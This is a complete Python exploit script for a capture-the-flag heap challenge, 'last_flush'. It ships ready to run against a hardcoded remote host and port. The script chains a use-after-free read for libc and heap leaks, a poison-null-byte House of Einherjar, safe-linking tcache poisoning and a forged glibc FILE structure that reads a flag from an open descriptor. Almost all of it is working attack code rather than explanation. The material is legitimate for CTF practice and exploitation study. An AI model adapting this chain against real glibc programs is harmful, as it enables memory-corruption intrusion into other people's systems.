#!/usr/bin/env python3
"""last_flush -- LMC Advanced CTF (Mekong Lance) PWN #5

"The archive has survived every flood. The nightly cleanup is another matter."

Exploit chain
-------------
1.  `SEAL` is a 64-bit number-guessing gate (80-guess budget) -> binary search
    (<= 64 guesses).  The successful guess *is* secret2 (DAT_001052e8).
2.  `PROBE` reports `64 - popcount(secret1 ^ guess)` (100-probe budget).
    One query for the weight plus 64 single-bit queries recover secret1
    (DAT_001052e0).
3.  The summary output is XORed with
        key = DAT_001052f8 ^ secret1 ^ secret2
    where DAT_001052f8 is the `fd` of the 0x500-byte chunk that the program
    frees at startup -> `main_arena + 0x60`.  Freeing our own 0x500 chunk into
    an empty unsorted bin leaks that exact value (and therefore libc base).
4.  `REVIEW` does not check the `dropped` flag -> UAF read.  Freeing two
    adjacent 0x260 chunks exposes their safe-linked tcache `next` pointers,
    which yields the exact heap address of our records.
5.  `COMPACT <id>` frees the record, re-allocates it, copies the data back and
    then writes a NUL at `chunk + len` -> off-by-null (poison null byte) on the
    *next* chunk's size field.  With `len = 600` (chunk 0x260) and the next
    chunk being a 0x1000 chunk (size 0x1001), only PREV_INUSE is cleared, and
    the chunk's `prev_size` was written by us -> House of Einherjar.
    Freeing the 0x1000 chunk backward-consolidates into the still-live record
    B, producing a 0x1260 free chunk in the unsorted bin that overlaps B.
6.  Carving a 600-byte record Z out of that merged chunk makes Z overlap B.
    `DROP B` then frees Z's chunk header into tcache[0x260]; `WRITE Z 0 <fd>`
    poisons the safe-linked `next` pointer.
7.  `OPEN_SUMMARY` makes glibc `fopen` malloc a 0x1d8-byte FILE.  Because the
    merged chunk's remainder is the unsorted `last_remainder`, the summary
    FILE lands at a fully deterministic address (chunk right after Z).
8.  Two 600-byte `STORE`s pop the poisoned tcache entries: the first returns
    the real chunk, the second returns the summary FILE.  The 600-byte payload
    overwrites it with a fake FILE whose `_fileno` is 4 (the descriptor the
    program opened on /run/challenge/flag and never used) and whose `_flags`
    keep the stdio magic without `_IO_NO_READS`; the 0x88 bytes past the FILE
    chunk are crafted as the header of the record allocated right after it.
9.  `REVIEW_SUMMARY 256` -> `fread()` now reads the flag from fd 4; the bytes
    are XORed with the known key, so we decrypt and print them.

Target: 47.131.225.172:19702  (Debian 12, glibc 2.36-9+deb12u14)
"""
import argparse
import os
import re
import socket
import struct
import subprocess
import sys
import time

MASK = (1 << 64) - 1
PROMPT = b'archive> '

HERE = os.path.dirname(os.path.abspath(__file__))
EXTRACTED = os.path.join(HERE, 'extracted')

# glibc 2.36-9+deb12u14 (shipped libc.so.6)
MAIN_ARENA = 0x1d3c60
UNSORTED_OFF = MAIN_ARENA + 0x60      # main_arena.bins[0] - 2*SIZE_SZ
IO_FILE_JUMPS = 0x1d05e0

FLAG_RE = re.compile(rb'(?:LMC|MPTC|HTB|picoCTF|flag)\{[^}\r\n\x00]*\}', re.I)


class Blocked(Exception):
    """A candidate descriptor blocked in read(); the connection is wedged."""


def p64(x):
    return struct.pack('<Q', x & MASK)


def u64(b):
    return struct.unpack('<Q', b[:8])[0]


class Conn:
    """Line protocol: the program prints 'archive> ' before every read."""

    def __init__(self, host=None, port=None, argv=None, timeout=20):
        self.timeout = timeout
        if argv is not None:
            self.p = subprocess.Popen(argv, stdin=subprocess.PIPE,
                                      stdout=subprocess.PIPE,
                                      stderr=subprocess.DEVNULL)
            self.sock = None
        else:
            self.sock = socket.create_connection((host, port), timeout=timeout)
            self.sock.settimeout(timeout)
            self.p = None
        self.buf = b''
        self._recv_until(PROMPT)

    # --- raw io ---
    def _fill(self):
        if self.sock is not None:
            try:
                d = self.sock.recv(65536)
            except socket.timeout:
                raise TimeoutError('read timed out')
            if not d:
                return False
            self.buf += d
            return True
        d = self.p.stdout.read1(65536) if hasattr(self.p.stdout, 'read1') else os.read(self.p.stdout.fileno(), 65536)
        if not d:
            return False
        self.buf += d
        return True

    def _recv_until(self, marker):
        while marker not in self.buf:
            if not self._fill():
                raise EOFError('connection closed')
        i = self.buf.index(marker)
        out, self.buf = self.buf[:i], self.buf[i + len(marker):]
        return out

    def _send(self, data):
        if self.sock is not None:
            self.sock.sendall(data)
        else:
            self.p.stdin.write(data)
            self.p.stdin.flush()

    def cmd(self, line):
        if isinstance(line, str):
            line = line.encode()
        self._send(line + b'\n')
        return self._recv_until(PROMPT)

    def set_read_timeout(self, t):
        if self.sock is not None:
            self.sock.settimeout(t)

    def close(self):
        try:
            if self.sock is not None:
                self.sock.close()
            else:
                self.p.kill()
        except Exception:
            pass

    # --- program commands ---
    def seal(self):
        lo, hi = 0, MASK
        while lo <= hi:
            mid = (lo + hi) // 2
            r = self.cmd('SEAL %016x' % mid)
            if b'sealed open' in r:
                return mid
            if b'higher' in r:
                lo = mid + 1
            elif b'lower' in r:
                hi = mid - 1
            else:
                raise RuntimeError('SEAL: %r' % r)
        raise RuntimeError('seal failed')

    def probe(self, val):
        r = self.cmd('PROBE %016x' % (val & MASK))
        m = re.search(rb'similarity (\d+)', r)
        if not m:
            raise RuntimeError('PROBE: %r' % r)
        return int(m.group(1))

    def recover_secret1(self):
        base = self.probe(0)
        v = 0
        for i in range(64):
            if self.probe(1 << i) > base:
                v |= 1 << i
        return v

    def store(self, length, data):
        assert len(data) == length
        r = self.cmd(b'STORE %d %s' % (length, data.hex().encode()))
        m = re.search(rb'stored id=(\d+)', r)
        if not m:
            raise RuntimeError('STORE(%d): %r' % (length, r))
        return int(m.group(1))

    def compact(self, i):
        r = self.cmd('COMPACT %d' % i)
        if b'compacted' not in r:
            raise RuntimeError('COMPACT(%d): %r' % (i, r))
        return r

    def drop(self, i):
        r = self.cmd('DROP %d' % i)
        if b'dropped id=%d' % i not in r:
            raise RuntimeError('DROP(%d): %r' % (i, r))
        return r

    def write(self, i, off, data):
        r = self.cmd(b'WRITE %d %d %s' % (i, off, data.hex().encode()))
        if b'wrote id=%d' % i not in r:
            raise RuntimeError('WRITE(%d,%d): %r' % (i, off, r))
        return r

    def review(self, i, off, n):
        r = self.cmd('REVIEW %d %d %d' % (i, off, n))
        for ln in r.split(b'\n'):
            ln = ln.strip()
            if ln and len(ln) == 2 * n and re.fullmatch(rb'[0-9a-f]+', ln):
                return bytes.fromhex(ln.decode())
        raise RuntimeError('REVIEW(%d,%d,%d): %r' % (i, off, n, r))

    def open_summary(self):
        r = self.cmd('OPEN_SUMMARY')
        if b'summary opened' not in r:
            raise RuntimeError('OPEN_SUMMARY: %r' % r)
        return r

    def review_summary(self, n):
        r = self.cmd('REVIEW_SUMMARY %d' % n)
        if b'refused' in r:
            return None
        for ln in r.split(b'\n'):
            ln = ln.strip()
            if ln and re.fullmatch(rb'[0-9a-f]+', ln) and len(ln) % 2 == 0:
                return bytes.fromhex(ln.decode())
        return b''


def make_fake_file(file_addr, libc, fileno, buf_addr=None):
    fake = bytearray(600)
    struct.pack_into('<I', fake, 0x00, 0xfbad0000)   # _flags: stdio magic, no _IO_NO_READS
    struct.pack_into('<Q', fake, 0x68, 0)            # _chain
    struct.pack_into('<i', fake, 0x70, fileno)       # _fileno <- target descriptor
    struct.pack_into('<i', fake, 0x74, 0)            # _flags2
    struct.pack_into('<Q', fake, 0x78, 0)            # _old_offset
    struct.pack_into('<Q', fake, 0x88, file_addr + 0xe0)   # _lock (inside chunk)
    struct.pack_into('<Q', fake, 0x90, 0)            # _offset
    struct.pack_into('<Q', fake, 0x98, 0)            # _codecvt
    struct.pack_into('<Q', fake, 0xa0, file_addr + 0xf0)   # _wide_data (inside chunk)
    struct.pack_into('<i', fake, 0xc0, 0)            # _mode = 0
    struct.pack_into('<Q', fake, 0xd8, libc + IO_FILE_JUMPS)  # vtable
    if buf_addr is not None:
        # Pre-set a read buffer inside a live record so fread() skips
        # _IO_doallocbuf() and the extra malloc() it performs.
        struct.pack_into('<Q', fake, 0x38, buf_addr)          # _IO_buf_base
        struct.pack_into('<Q', fake, 0x40, buf_addr + 0x200)  # _IO_buf_end
    # The write is 600 bytes but the FILE chunk is only 0x1e0: the tail is the
    # chunk header of the record allocated right after it (kept valid).
    struct.pack_into('<Q', fake, 0x1d0, 0)           # prev_size
    struct.pack_into('<Q', fake, 0x1d8, 0x261)       # size | PREV_INUSE
    return bytes(fake)


def exploit(c, log, fd_candidates):
    secret2 = c.seal()
    secret1 = c.recover_secret1()
    log('[+] secret1 = %#018x  secret2 = %#018x' % (secret1, secret2))

    # --- libc leak: lone 0x500 chunk in the unsorted bin ----------------
    a = c.store(0x4f8, b'\x00' * 0x4f8)
    G = c.store(600, b'\x00' * 600)          # guard: free(a) must not hit top
    c.drop(a)
    L = u64(c.review(a, 0, 8))
    libc = L - UNSORTED_OFF
    if libc & 0xfff:
        raise RuntimeError('libc leak not page aligned: %#x' % libc)
    log('[+] unsorted fd = %#x -> libc = %#x' % (L, libc))
    c.store(0x4f8, b'\x00' * 0x4f8)          # take the chunk back

    # --- heap leak: safe-linked tcache next pointers --------------------
    p0 = c.store(600, b'\x00' * 600)
    p1 = c.store(600, b'\x00' * 600)
    c.drop(p0)
    c.drop(p1)
    n1 = u64(c.review(p1, 0, 8))             # (d1>>12) ^ d0
    n0 = u64(c.review(p0, 0, 8))             # d0>>12   (next == NULL)
    cands = [d0 for d0 in ((n0 << 12) | low for low in range(0x1000))
             if ((d0 + 0x260) >> 12) ^ d0 == n1]
    if len(cands) != 1:
        raise RuntimeError('heap solve ambiguous: %r' % [hex(x) for x in cands])
    d0 = cands[0]
    d1 = d0 + 0x260
    c.store(600, b'\x00' * 600)              # retake p1
    c.store(600, b'\x00' * 600)              # retake p0
    log('[+] heap chunks %#x / %#x' % (d0, d1))

    # --- House of Einherjar --------------------------------------------
    Bc = d1 + 0x250                          # next chunk from top
    Bm = Bc + 0x10
    Cc = Bc + 0x260
    payload = bytearray(600)
    payload[0x00:0x08] = p64(Bc + 0x20)      # fake chunk fd
    payload[0x08:0x10] = p64(Bc + 0x30)      # fake chunk bk
    payload[0x28:0x30] = p64(Bc)             # fd->bk == Bc
    payload[0x30:0x38] = p64(Bc)             # bk->fd == Bc
    payload[0x250:0x258] = p64(0x260)        # C.prev_size
    B = c.store(600, bytes(payload))
    C = c.store(0xff8, b'\x00' * 0xff8)      # 0x1000 chunk right after B
    D = c.store(600, b'\x00' * 600)          # barrier so C is not top-adjacent
    c.compact(B)                             # off-by-null clears C's PREV_INUSE
    c.drop(C)                                # backward consolidate into B
    Z = c.store(600, b'\x00' * 600)          # carved from merged chunk, overlaps B
    log('[+] einherjar merged chunk at %#x, Z id=%d' % (Bc, Z))

    # --- summary FILE lands right after Z ------------------------------
    c.open_summary()
    FILE = Cc + 0x10
    Q = c.store(600, b'\x00' * 600)          # record right after the FILE chunk
    log('[+] summary FILE @ %#x (Q id=%d)' % (FILE, Q))

    # --- tcache poison -------------------------------------------------
    c.drop(G)                                # second entry -> tcache count 2
    c.drop(B)                                # free Z's chunk header (0x260)
    c.write(Z, 0, p64(FILE ^ (Bm >> 12)))    # safe-linked next -> FILE
    c.store(600, b'\x00' * 600)              # pops the real chunk
    log('[+] tcache poisoned')

    # --- pop the FILE chunk and read the flag descriptor --------------
    # The service wrapper keeps a couple of extra descriptors open, so the
    # flag file is not necessarily fd 4: journal/flag/summary land on the
    # first free descriptors after the wrapper's.  Try the likely ones first;
    # a descriptor that blocks in read() wedges the process, so the caller
    # rotates the order on the next connection.
    fake_id = c.store(600, make_fake_file(FILE, libc, fd_candidates[0], buf_addr=Bm))
    log('[+] fake FILE installed (record id=%d)' % fake_id)
    key = p64(L ^ secret1 ^ secret2)
    log('[+] key = %s' % key.hex())

    for n, fd in enumerate(fd_candidates):
        if n:
            # rewrite the struct with the next candidate descriptor
            c.write(fake_id, 0, make_fake_file(FILE, libc, fd, buf_addr=Bm))
        c.set_read_timeout(6.0)
        try:
            out = c.review_summary(0x100)
        except TimeoutError:
            log('[.] fd %d blocked in read(), rotating' % fd)
            raise Blocked(fd)
        finally:
            c.set_read_timeout(c.timeout)
        if out is None:
            log('[.] fd %d is a socket descriptor, skipped' % fd)
            continue
        if not out:
            log('[.] fd %d returned no data' % fd)
            continue
        pt = bytes(ch ^ key[i % 8] for i, ch in enumerate(out))
        log('[.] fd %d -> %r' % (fd, pt[:80]))
        m = FLAG_RE.search(pt)
        if m and b'wrong_descriptor' not in pt:
            return m.group(0).decode()
    return None



def main():
    ap = argparse.ArgumentParser(description='last_flush exploit (LMC pwn #5)')
    ap.add_argument('--host', default='47.131.225.172')
    ap.add_argument('--port', type=int, default=19702)
    ap.add_argument('--local', nargs='?', const='auto', default=None,
                    help='run a local binary instead (patched copy preferred)')
    ap.add_argument('--retries', type=int, default=4)
    args = ap.parse_args()

    log = lambda m: print(m, flush=True)
    if args.local:
        if args.local == 'auto':
            patched = os.path.join(EXTRACTED, 'last_flush_local')
            binary = patched if os.path.exists(patched) else os.path.join(EXTRACTED, 'last_flush')
        else:
            binary = args.local
        ld = os.path.join(EXTRACTED, 'ld-linux-x86-64.so.2')
        argv = [ld, '--library-path', os.path.dirname(os.path.abspath(binary)), binary]
    else:
        argv = None

    # The wrapper in front of the service keeps extra descriptors open, so the
    # flag file ends up on a higher descriptor than 4 (verified: journal=5,
    # flag=6, summary=7).  Locally the flag is plain fd 4.
    order = [4, 5, 3, 6, 7, 8] if args.local else [6, 7, 5, 8, 9, 10, 4, 3]

    for attempt in range(1, args.retries + 1):
        c = None
        try:
            c = Conn(host=args.host, port=args.port, argv=argv)
            flag = exploit(c, log, order)
        except Blocked as e:
            log('[!] attempt %d: fd %s blocked, rotating candidate order' % (attempt, e))
            flag = None
            if order:
                order = order[1:] + order[:1]
        except Exception as e:                      # noqa: BLE001 - retry on drift
            log('[!] attempt %d failed: %s' % (attempt, e))
            flag = None
        finally:
            if c:
                c.close()
        if flag:
            print('[+] FLAG: %s' % flag)
            return 0
        log('[!] attempt %d produced no flag' % attempt)
        time.sleep(0.5)
    print('[-] exploit failed')
    return 1


if __name__ == '__main__':
    sys.exit(main())
